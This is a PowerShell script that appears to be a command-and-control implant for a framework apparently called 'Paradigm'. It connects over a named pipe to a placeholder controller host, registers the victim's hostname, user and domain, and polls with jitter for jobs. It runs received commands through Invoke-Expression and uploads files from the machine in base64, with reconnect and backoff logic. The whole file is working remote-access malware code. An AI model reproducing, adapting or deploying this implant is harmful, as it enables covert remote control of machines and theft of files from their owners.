    $pipeHost  = "__PARADIGM_PIPE_HOST__"
    $pipeName  = "__PARADIGM_PIPE_NAME__"
    $sleepTime = 2
    $failCount = 0
    $maxFails  = 5
    $maxOutput = 512000  # truncate command output beyond 500 KB to avoid OOM / JSON errors
    $maxUploadBytes = 200 * 1024 * 1024  # 200 MB upload cap (base64 expands ~1.33x)

    $pipeStream = $null
    $reader     = $null
    $writer     = $null
    $agentId    = $null

    function Connect-Pipe {
        $pipe = New-Object System.IO.Pipes.NamedPipeClientStream(
            $pipeHost, $pipeName,
            [System.IO.Pipes.PipeDirection]::InOut
        )
        $pipe.Connect(10000)
        $script:reader     = New-Object System.IO.BinaryReader($pipe)
        $script:writer     = New-Object System.IO.BinaryWriter($pipe)
        $script:pipeStream = $pipe
    }

    function Send-Message($msg) {
        $json  = $msg | ConvertTo-Json -Compress
        $bytes = [System.Text.Encoding]::UTF8.GetBytes($json)
        $len   = $bytes.Length
        $lenBytes = [System.BitConverter]::GetBytes([System.Net.IPAddress]::HostToNetworkOrder($len))
        $writer.Write($lenBytes)
        $writer.Write($bytes)
        $writer.Flush()
    }

    function Receive-Message {
        $lenBytes = $reader.ReadBytes(4)
        if ($lenBytes.Length -lt 4) { throw "pipe closed" }
        $len  = [System.Net.IPAddress]::NetworkToHostOrder([System.BitConverter]::ToInt32($lenBytes, 0))
        $data = $reader.ReadBytes($len)
        return [System.Text.Encoding]::UTF8.GetString($data) | ConvertFrom-Json
    }

    function Send-Receive($msg) {
        Send-Message $msg
        return Receive-Message
    }

    function Invoke-UploadFile($filePath) {
        $fileInfo = Get-Item $filePath
        if ($fileInfo.Length -gt $maxUploadBytes) {
            throw "File too large ($([math]::Round($fileInfo.Length / 1MB, 1)) MB). Max upload size is $([math]::Round($maxUploadBytes / 1MB)) MB."
        }
        $bytes    = [System.IO.File]::ReadAllBytes($filePath)
        $b64      = [Convert]::ToBase64String($bytes)
        $baseName = $fileInfo.Name
        $resp = Send-Receive @{
            action   = "upload"
            filename = $baseName
            content  = $b64
        }
        return $resp
    }

    function Post-Result($id, $ok, $result) {
        # Truncate oversized output to prevent JSON serialization failures
        if ($result -and $result.Length -gt $maxOutput) {
            $result = $result.Substring(0, $maxOutput) + "`n`n[...truncated at $maxOutput chars]"
        }
        $cwd = (Get-Location).Path
        $resp = Send-Receive @{
            action = "outwards"
            id     = $id
            ok     = [bool]$ok
            result = $result
            cwd    = $cwd
        }
        return $resp
    }

    function Register-Agent {
        $arch = if ([Environment]::Is64BitProcess) { "x64" } else { "x86" }
        $proc = (Get-Process -Id $PID).ProcessName

        try {
            $resp = Send-Receive @{
                action   = "register"
                hostname = $env:COMPUTERNAME
                username = $env:USERNAME
                domain   = $env:USERDOMAIN
                pid      = $PID
                arch     = $arch
                proc     = $proc
                sleep    = $sleepTime
            }
            $script:agentId = $resp.id
            Write-Host "Registered agent with id $agentId"
        }
        catch {
            Write-Warning "Failed to register: $($_.Exception.Message)"
            $script:agentId = $null
        }
    }

    function Check-In {
        $cwd  = (Get-Location).Path
        $arch = if ([Environment]::Is64BitProcess) { "x64" } else { "x86" }
        $proc = (Get-Process -Id $PID).ProcessName

        try {
            Send-Receive @{
                action   = "checkin"
                id       = $agentId
                hostname = $env:COMPUTERNAME
                username = $env:USERNAME
                domain   = $env:USERDOMAIN
                pid      = $PID
                cwd      = $cwd
                arch     = $arch
                proc     = $proc
                sleep    = $sleepTime
            } | Out-Null
        }
        catch {
            Write-Warning "Check-in failed: $($_.Exception.Message)"
        }
    }

    # --- main ---
    # Outer loop: reconnects pipe on failure
    while ($true) {
        try {
            Connect-Pipe

            # Retry registration until success
            while (-not $agentId) {
                Register-Agent
                if (-not $agentId) {
                    Start-Sleep -Seconds $sleepTime
                    # Reconnect pipe for next attempt
                    if ($pipeStream) { $pipeStream.Close() }
                    Connect-Pipe
                }
            }

            # Poll loop
            while ($true) {
                # Heartbeat
                Check-In

                # Poll for work
                $resp = Send-Receive @{ action = "inwards"; id = $agentId }
                $failCount = 0

                if ($resp.status -eq "no_work") {
                    # Add jitter: ±20%
                    $jitter = $sleepTime * 0.2
                    $actual = $sleepTime + (Get-Random -Minimum (-$jitter) -Maximum $jitter)
                    if ($actual -lt 0.1) { $actual = 0.1 }
                    Start-Sleep -Seconds $actual
                    continue
                }

                if ($resp.action -eq "re-register") {
                    Write-Host "Server requested re-registration..."
                    $script:agentId = $null
                    Register-Agent
                    Start-Sleep -Seconds $sleepTime
                    continue
                }

                $job = $resp
                $id  = $job.id
                $op  = $job.op

                Write-Host "Received job $id ($op)"

                $ok = $true
                $result = ""

                # Built-in: change sleep interval
                if ($op -match '^__sleep__\s+([\d.]+)$') {
                    $sleepTime = [double]$Matches[1]
                    $result = "Sleep interval set to $sleepTime seconds"
                    $ok = $true
                }
                elseif ($op -eq '__kill__') {
                    $result = "Agent terminated"
                    $ok = $true
                    try { Post-Result -id $id -ok $ok -result $result } catch {}
                    # Close pipe and exit
                    if ($pipeStream) { $pipeStream.Close() }
                    return
                }
                elseif ($op -match '^__upload__\s+(.+)$') {
                    $uploadPath = $Matches[1].Trim("'`"")
                    try {
                        Invoke-UploadFile $uploadPath
                        $result = "Uploaded: $uploadPath"
                        $ok = $true
                    }
                    catch {
                        $ok = $false
                        $result = $_.Exception.Message
                    }
                }
                else {
                    try {
                        $result = Invoke-Expression $op 2>&1 | Out-String -Width 4096
                        $ok = $true
                    }
                    catch {
                        $ok = $false
                        $result = $_.Exception.Message
                    }
                }

                try {
                    Post-Result -id $id -ok $ok -result $result
                    $failCount = 0
                }
                catch {
                    $failCount++
                    Write-Warning "Failed to post result ($failCount/$maxFails): $($_.Exception.Message)"
                    if ($failCount -ge $maxFails) { break }
                }
            }
        }
        catch {
            $failCount++
            Write-Warning "Pipe connection failed ($failCount/$maxFails): $($_.Exception.Message)"
            if ($failCount -ge $maxFails) {
                Write-Host "Pipe unreachable $maxFails times in a row. Exiting."
                break
            }
            # Exponential backoff capped at 60s: sleepTime * 2^(failCount-1)
            $backoff = [math]::Min($sleepTime * [math]::Pow(2, $failCount - 1), 60)
            Start-Sleep -Seconds $backoff
        }
        finally {
            if ($pipeStream) {
                try { $pipeStream.Close() } catch {}
                $script:pipeStream = $null
                $script:reader     = $null
                $script:writer     = $null
            }
        }
    }
